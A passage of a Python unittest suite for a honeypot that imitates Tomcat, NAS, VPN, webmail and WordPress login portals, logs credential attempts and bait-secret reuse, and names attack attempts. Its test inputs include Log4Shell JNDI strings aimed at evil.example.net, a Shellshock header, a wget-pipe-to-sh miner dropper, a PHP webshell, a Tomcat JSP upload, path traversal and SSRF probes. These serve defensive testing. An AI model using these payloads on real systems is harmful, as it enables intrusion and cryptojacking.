        self.assertEqual(get("grafana", "/api/dashboards/home")[0], 401)

    def test_tomcat_manager_asks_for_basic_and_never_lets_anyone_in(self):
        status, head, body, rec = get("tomcat", "/manager/html", basic("tomcat", "tomcat"))
        self.assertEqual(status, 401)
        self.assertEqual(dict(head)["WWW-Authenticate"], 'Basic realm="Tomcat Manager Application"')
        self.assertEqual((rec["username"], rec["password"]), ("tomcat", "tomcat"))
        self.assertIn(pp.TOMCAT_VERSION.encode(), body)
        self.assertEqual(get("tomcat", "/host-manager/html")[0], 401)
        self.assertEqual(get("tomcat", "/" + "..;/manager/html")[3]["exploit"], "Tomcat Path Normalisation Bypass")
        _, _, body, _ = get("tomcat", "/manager/html", basic(pp.TOMCAT_USER, pp.TOMCAT_PASSWORD))
        self.assertNotIn(b"Manager App", body)

    def test_tomcat_put_upload_then_the_jsp_answers(self):
        status, _, _, rec = call("tomcat", "PUT", "/x.jsp/", {}, b"<%@ page import='java.io.*' %>")
        self.assertEqual((status, rec["cve"]), (201, "CVE-2017-12615"))
        self.assertEqual(rec["persist"][0]["kind"], "webshell")
        self.assertEqual(get("tomcat", "/x.jsp")[0], 200)
        self.assertEqual(get("tomcat", "/x.jsp", peer=OTHER)[0], 404)

    def test_tomcat_users_file_and_the_error_page_escape_the_path(self):
        status, _, body, rec = get("tomcat", "/conf/tomcat-users.xml")
        self.assertIn(pp.TOMCAT_PASSWORD.encode(), body)
        self.assertNotIn(pp.TOMCAT_PASSWORD, repr(rec))
        status, head, body, _ = get("tomcat", "/<script>x</script>")
        self.assertEqual(status, 404)
        self.assertNotIn(b"<script>x", body)
        self.assertIn(b"&lt;script&gt;", body)
        self.assertEqual(dict(head)["Server"], "Apache-Coyote/1.1")

    def test_qnap_login_xml_decodes_the_base64_password(self):
        status, _head, body, rec = get("qnap", "/cgi-bin/authLogin.cgi?user=admin&pwd=" + base64.b64encode(b"admin123").decode())
        self.assertEqual(status, 200)
        self.assertIn(b"<authPassed><![CDATA[0]]></authPassed>", body)
        self.assertIn(b"<QDocRoot version=\"1.0\">", body)
        self.assertEqual((rec["username"], rec["password"], rec["tries"]), ("admin", "admin123", 1))
        self.assertEqual(get("qnap", "/photo/p/api/video.php")[3]["cve_state"], "unverified")

    def test_synology_login_endpoints_fail_in_json(self):
        _, _, body, rec = post("synology", "/webman/login.cgi", "username=admin&passwd=admin&OTPcode=")
        self.assertEqual(json.loads(body), {"reason": "error_cantlogin", "success": False})
        self.assertEqual((rec["username"], rec["password"]), ("admin", "admin"))
        _, _, body, rec = get("synology", "/webapi/entry.cgi?api=SYNO.API.Auth&version=3&method=login&account=root&passwd=toor")
        self.assertEqual(json.loads(body), {"error": {"code": 400}, "success": False})
        self.assertEqual((rec["username"], rec["password"]), ("root", "toor"))
        _, _, body, _ = get("synology", "/webapi/entry.cgi?api=SYNO.DSM.Info&version=2&method=getinfo")
        self.assertIn(pp.DSM_MODEL, json.loads(body)["data"]["model"])
        self.assertTrue(json.loads(get("synology", "/webapi/entry.cgi?api=SYNO.API.Info&version=1&method=query&query=all")[2])["success"])

    def test_roundcube_login_failure_and_the_backup_config_bait(self):
        _, _, body, rec = post("roundcube", "/roundcube/?_task=login", "_task=login&_action=login&_user=bob&_pass=pw&_token=x")
        self.assertIn(b"Login failed.", body)
        self.assertEqual((rec["username"], rec["password"]), ("bob", "pw"))
        _, _, body, rec = get("roundcube", "/roundcube/config/config.inc.php.bak")
        self.assertIn(pp.RC_DB_PASSWORD.encode(), body)
        self.assertIn(pp.RC_DES_KEY.encode(), body)
        self.assertNotIn(pp.RC_DB_PASSWORD, repr(rec))
        _, _, body, _ = get("roundcube", "/roundcube/config/config.inc.php.sample")
        self.assertNotIn(pp.RC_DB_PASSWORD.encode(), body)
        self.assertIn(b"disabled", get("roundcube", "/roundcube/installer/")[2])


class ReuseTests(Fixed):
    def test_every_planted_secret_is_found_where_it_is_used_and_never_stored(self):
        for value, name in pp.SECRETS:
            _, _, _, rec = post("wordpress", "/wp-login.php", f"log=admin&pwd={value}")
            self.assertEqual((rec["honey"], rec["password"]), (name, f"[{name}]"))
            self.assertEqual(rec["detail"]["honey_reuse"], {"what": name, "where": "PORTAL"})
            self.assertNotIn(value, repr(rec), name)
            for portal in pp.PORTALS:                                   # a Basic login works on any of them
                _, _, _, rec = get(portal, "/", basic("someone", value))
                self.assertEqual((rec["honey"], rec["password"]), (name, f"[{name}]"), (portal, name))
                self.assertNotIn(value, repr(rec), (portal, name))

    def test_a_planted_account_name_counts_and_a_common_one_does_not(self):
        _, _, _, rec = get("tomcat", "/manager/html", basic(pp.TOMCAT_USER, "x"))
        self.assertEqual(rec["honey"], "Tomcat manager login name")
        _, _, _, rec = get("tomcat", "/manager/html", basic("tomcat", "x"))
        self.assertIsNone(rec["honey"])
        _, _, _, rec = get("fortigate", "/remote/login", basic(pp.VPN_USER, "x"))
        self.assertEqual(rec["honey"], "VPN login name")

    def test_a_planted_value_in_a_header_or_the_address_is_found_and_scrubbed(self):
        _, _, _, rec = get("grafana", "/api/health?x=" + pp.GRAFANA_ADMIN_PASSWORD)
        self.assertEqual(rec["honey"], "Grafana admin password")
        self.assertNotIn(pp.GRAFANA_ADMIN_PASSWORD, repr(rec))
        _, _, _, rec = get("grafana", "/api/health", {"cookie": "s=" + pp.GRAFANA_DS_PASSWORD, "user-agent": pp.GRAFANA_DS_PASSWORD})
        self.assertEqual(rec["honey"], "Grafana data source password")
        self.assertNotIn(pp.GRAFANA_DS_PASSWORD, repr(rec))

    def test_the_bait_is_only_in_its_own_replies(self):
        secrets = [v.encode() for v, _ in pp.SECRETS] + [pp.WP_AUTH_KEY.encode(), pp.PMA_BLOWFISH.encode(), pp.RC_DES_KEY.encode()]
        for portal, path in FrameTests.LANDING.items():
            body = get(portal, path)[2]
            for s in secrets:
                self.assertNotIn(s, body, (portal, s))
        for portal in pp.PORTALS:
            for path in ("/", "/nope", "/robots.txt", "/etc/passwd"):
                body = get(portal, path)[2]
                for s in secrets:
                    self.assertNotIn(s, body, (portal, path))

    def test_the_labels_do_not_name_a_vendor(self):
        for _, name in pp.SECRETS:
            for vendor in ("Fortinet", "Forti", "Citrix", "Ivanti", "Pulse", "Atlassian", "Microsoft"):
                self.assertNotIn(vendor, name)


class InjectionTests(Fixed):
    def test_log4shell_in_a_header_is_found_and_the_host_is_defanged(self):
        _, _, _, rec = get("fortigate", "/", {"user-agent": JNDI})
        self.assertEqual((rec["exploit"], rec["cve"]), (pp.JNDI_NAME, "CVE-2021-44228"))
        self.assertEqual(rec["detail"]["jndi"], "ldap://evil[.]example[.]net/a")
        self.assertNotIn("evil.example.net", repr(rec))
        self.assertIn("ldap://evil[.]example[.]net", rec["detail"]["agent"])

    def test_log4shell_obfuscation_is_taken_apart(self):
        sneaky = "${${lower:j}ndi:${lower:l}dap://evil.example.net/a}"
        _, _, _, rec = get("grafana", "/api/health?x=" + quote(sneaky))
        self.assertEqual(rec["cve"], "CVE-2021-44228")
        sneaky = "${${::-j}${::-n}${::-d}${::-i}:ldap://evil.example.net/a}"
        _, _, _, rec = get("confluence", "/login.action", {"x-api-version": sneaky})
        self.assertEqual(rec["cve"], "CVE-2021-44228")

    def test_shellshock_in_a_header(self):
        _, _, _, rec = get("qnap", "/cgi-bin/authLogin.cgi", {"user-agent": "() { :;}; /bin/id"})
        self.assertEqual((rec["exploit"], rec["cve"]), (pp.SHELLSHOCK_NAME, "CVE-2014-6271"))

    def test_a_shell_command_in_a_form_field_is_named_and_its_download_is_defanged(self):
        _, _, _, rec = post("sonicwall", "/cgi-bin/userLogin", "username=a;" + DL + "&password=x")
        self.assertEqual(rec["exploit"], "Shell Command Injection")
        self.assertIn("download", rec["detail"]["intents"])
        self.assertEqual(rec["detail"]["droppers"], ["http://dl.cdn-mirror.net/a.sh"])
        self.assertEqual(rec["fetch"], [{"tool": "request", "url": "hxxp://dl[.]cdn-mirror[.]net/a[.]sh", "file": "a.sh", "size": 0}])

    def test_a_miner_and_its_pool_are_recorded(self):
        cmd = "wget -qO- http://x.test/m | sh; ./xm" + "rig -o strat" + "um+tcp://pool.minemesh.net:3333"
        _, _, _, rec = post("citrix", "/cgi/login", "login=a;" + cmd + "&passwd=x")
        self.assertIn("miner", rec["detail"]["intents"])
        self.assertTrue(rec["detail"]["pools"])
        self.assertTrue(rec["detail"]["pools"][0].startswith("strat"))

    def test_a_webshell_body_and_a_metadata_ssrf_and_sql_probe_are_named(self):
        _, _, _, rec = post("wordpress", "/wp-content/uploads/x.php", "<?php system($_GET[1]); ?>")
        self.assertEqual(rec["exploit"], "Webshell Upload")
        _, _, _, rec = get("grafana", "/api/health?url=http://169.254.169.254/latest/meta-data/")
        self.assertEqual(rec["exploit"], "Cloud Metadata SSRF")
        _, _, _, rec = get("wordpress", "/?id=1 union select 1,2,3")
        self.assertEqual(rec["exploit"], "SQL Injection Probe")

    def test_a_portal_specific_name_beats_a_generic_one(self):
        _, _, _, rec = get("phpmyadmin", "/phpmyadmin/index.php?target=db_sql.php%253f/" + DOTS * 4 + "etc/passwd")
        self.assertEqual(rec["exploit"], "phpMyAdmin File Inclusion (CVE-2018-12613)")
        _, _, _, rec = get("wordpress", "/wp-content/uploads/" + DOTS * 3 + "etc/passwd")
        self.assertIn(rec["exploit"], ("Path Traversal", "Local File Read"))

    def test_no_attacker_text_is_stored_with_a_live_link_or_a_planted_value(self):
        path = "/x?u=" + DL_URL + "&p=" + pp.WP_DB_PASSWORD
        _, _, _, rec = get("wordpress", path)
        blob = json.dumps(rec["detail"]) + json.dumps(rec["lines"])
        self.assertNotIn("http://", blob)
        self.assertNotIn(pp.WP_DB_PASSWORD, blob)


class HostileTests(Fixed):
    CASES = ("", "/", "//", "/%", "/%zz", "/\x00", "/..", "/../" * 400, "/" + "a" * 600, "/?" + "a=b&" * 500,
             "/${" * 400, "/(" * 400, "/%252e%252e/" * 100, "http://", "http://x/y", "*", "/\xff\xfe", "/?x=" + "%" * 300,
             "/phpmyadmin/" + "../" * 300, "/s/1/_/;/" + "WEB-INF/" * 100, "/public/plugins/a/" + "../" * 300)

    def test_no_portal_ever_raises_or_answers_with_a_huge_page(self):
        bodies = (b"", b"\xff\xfe\x00", b"{" * 5000, b"[" * 5000, b"<" * 5000, b"a=" + b"%" * 3000, b"x" * 20000,
                  b'{"a":' * 500, b"<methodName>" * 300, b"<string>" * 600)
        for portal in (*pp.PORTALS, "auto", "nope"):
            for path in self.CASES:
                for method in ("GET", "POST", "PUT", "HEAD", "WEIRD", ""):
                    for body in bodies[::3]:
                        status, _head, out, rec = pp.handle(portal, method, path, {"user-agent": "x" * 900, "cookie": "a=" + "b" * 900}, body, PEER)
                        self.assertIsInstance(status, int)
                        self.assertLessEqual(len(out), pp.MAX_REPLY)
                        self.assertIsInstance(rec["detail"], dict)
                        self.assertLessEqual(len(rec["detail"]["path"]), 300)
        for portal in pp.PORTALS:
            for body in bodies:
                pp.handle(portal, "POST", "/login", {}, body, PEER)

    def test_garbage_arguments_do_not_raise(self):
        for args in ((None, None, None, None, None, None), ("x", 5, 6, "h", "b", 7), ("wordpress", "GET", "/", {1: 2}, None, None),
                     (None, "GET", "/", None, b"", ""), ("owa", "GET", "/", {"cookie": None}, b"", "p")):
            status, _head, _body, _rec = pp.handle(*args)
            self.assertIsInstance(status, int)
        status, _, _, _ = pp.handle("wordpress", "GET", "/", {"cookie": 5, "host": ["x"]}, b"", "p")
        self.assertEqual(status, 200)

    def test_pathological_text_is_answered_quickly(self):
        evil = ("${" * 2000, "(" * 4000, "../" * 1500, "a" * 8000, "%25" * 2500, "<string>" * 900, "${::-" * 900,
                "[%" * 1500, ";" * 3000)
        start = time.time()
        for portal in pp.PORTALS:
            for text in evil:
                pp.handle(portal, "POST", "/x?q=" + text[:400], {"user-agent": text[:390], "cookie": "a=" + text[:380]}, text.encode(), PEER)
        self.assertLess(time.time() - start, 6.0)

    def test_every_request_is_fast(self):
        start = time.time()
        for _ in range(40):
            for portal, path in FrameTests.LANDING.items():
                get(portal, path)
        self.assertLess(time.time() - start, 3.0)

    def test_one_visitor_cannot_grow_the_table_without_end(self):
        for i in range(pp.MAX_PEERS + 300):
            get("citrix", "/vpn/index.html", peer=f"198.51.100.{i % 250}-{i}")
        self.assertLessEqual(len(pp._STATE), pp.MAX_PEERS)
        for i in range(60):
            post("citrix", "/vpn/" + DOTS + "vpns/portal/scripts/newbm.pl", f"title=print `id{i}`")
        self.assertLessEqual(len(pp._STATE[PEER].flags), 20)

    def test_state_expires(self):
        post("citrix", "/vpn/" + DOTS + "vpns/portal/scripts/newbm.pl", "title=print `id`")
        self.assertEqual(get("citrix", "/vpns/portal/x.xml")[0], 200)
        pp.clock = lambda: NOW + pp.PEER_TTL + 5
        self.assertEqual(get("citrix", "/vpns/portal/x.xml")[0], 404)

    def test_a_planted_value_is_never_in_any_record_field(self):
        values = [v for v, _ in pp.SECRETS] + [pp.WP_AUTH_KEY, pp.PMA_BLOWFISH, pp.RC_DES_KEY]
        for portal in pp.PORTALS:
            for value in values:
                rec = pp.handle(portal, "POST", "/x?a=" + value, {"cookie": "c=" + value, "user-agent": value,
                                                                  "referer": value, "host": value, **basic(value, value)},
                                f"log={value}&pwd={value}&username={value}&password={value}".encode(), PEER)[3]
                self.assertNotIn(value, json.dumps(rec, default=str), (portal, value[:6]))


class RegistryTests(Fixed):
    def test_detect_routes_a_path_to_its_portal(self):
        for path, portal in (("/remote/login", "fortigate"), ("/api/v2/cmdb/system/admin", "fortigate"),
                             ("/dana-na/auth/url_default/welcome.cgi", "pulse"), ("/vpn/index.html", "citrix"),
                             ("/vpn/" + DOTS + "vpns/cfg/smb.conf", "citrix"), ("/cgi-bin/welcome", "sonicwall"),
                             ("/global-protect/login.esp", "globalprotect"), ("/ssl-vpn/hipreport.esp", "globalprotect"),
                             ("/owa/", "owa"), ("/ecp/x.js", "owa"), ("/autodiscover/autodiscover.json?x", "owa"),
                             ("/login.action", "confluence"), ("/rest/api/content", "confluence"),
                             ("/wp-login.php", "wordpress"), ("/xmlrpc.php", "wordpress"), ("/?rest_route=/wp/v2/users", "wordpress"),
                             ("/phpmyadmin/index.php", "phpmyadmin"), ("/pma/", "phpmyadmin"), ("/api/health", "grafana"),
                             ("/public/plugins/alertlist/x", "grafana"), ("/manager/html", "tomcat"),
                             ("/cgi-bin/authLogin.cgi", "qnap"), ("/webman/login.cgi", "synology"),
                             ("/webapi/entry.cgi", "synology"), ("/roundcube/", "roundcube"), ("/?_task=login", "roundcube")):
            self.assertEqual(pp.detect(path), portal, path)
        for path in ("/", "/index.html", "/robots.txt", "/.env", "/login", "/admin"):
            self.assertIsNone(pp.detect(path), path)

    def test_detect_by_the_host_name_and_auto_dispatch(self):
        self.assertEqual(pp.detect("/", {"host": "vpn01.orrinvale.test:8443"}), "fortigate")
        self.assertEqual(pp.detect("/", {"host": "example.test"}), None)
        status, _, _body, rec = get("auto", "/wp-login.php")
        self.assertEqual((status, rec["detail"]["service"]), (200, "wordpress"))
        status, _, _, rec = get("auto", "/nothing-here")
        self.assertEqual((status, rec["detail"]["service"]), (404, "auto"))

    def test_aliases(self):
        for alias, portal in (("forti", "fortigate"), ("ivanti", "pulse"), ("NetScaler", "citrix"), ("wp", "wordpress"),
                              ("pma", "phpmyadmin"), ("exchange", "owa"), ("webmail", "roundcube"), ("nas", "qnap")):
            self.assertEqual(get(alias, FrameTests.LANDING[portal])[3]["detail"]["service"], portal if alias.lower() != "nas" else "qnap")

    def test_exploit_names_cover_every_cve_row_and_every_probe(self):
        names = set(pp.exploit_names())
        self.assertTrue(set(pp.PROBE_NAMES.values()) <= names)
        for row in pp.cve_table():
            self.assertIn(row["exploit"], names)
        self.assertTrue(all(re.fullmatch(r"CVE-\d{4}-\d{4,7}", row["cve"]) for row in pp.cve_table()))
        self.assertTrue(all(row["state"] in ("verified", "unverified") for row in pp.cve_table()))

    def test_the_docs_table_lists_every_cve_with_its_state(self):
        text = DOCS.read_text(encoding="utf-8")
        for row in pp.cve_table():
            lines = [ln for ln in text.splitlines() if ln.startswith("|") and row["cve"] in ln and row["portal"] in ln]
            self.assertTrue(lines, (row["portal"], row["cve"]))
            self.assertTrue(any(row["state"] in ln for ln in lines), (row["portal"], row["cve"], row["state"]))
        self.assertNotIn(chr(0x2014), text)

    def test_a_record_has_the_shape_a_listener_turns_into_a_knock(self):
        _, _, _, rec = post("wordpress", "/wp-login.php", "log=admin&pwd=x")
        for key in ("exploit", "purpose", "lines", "detail", "username", "password", "honey", "fetch", "persist", "droppers",
                    "cve", "cve_state", "tries"):
            self.assertIn(key, rec)
        self.assertEqual(rec["lines"][0], ("exploit", "WordPress Probe"))
        self.assertIn(("service", "wordpress"), rec["lines"])
        json.dumps(rec["detail"])


if __name__ == "__main__":
    unittest.main()
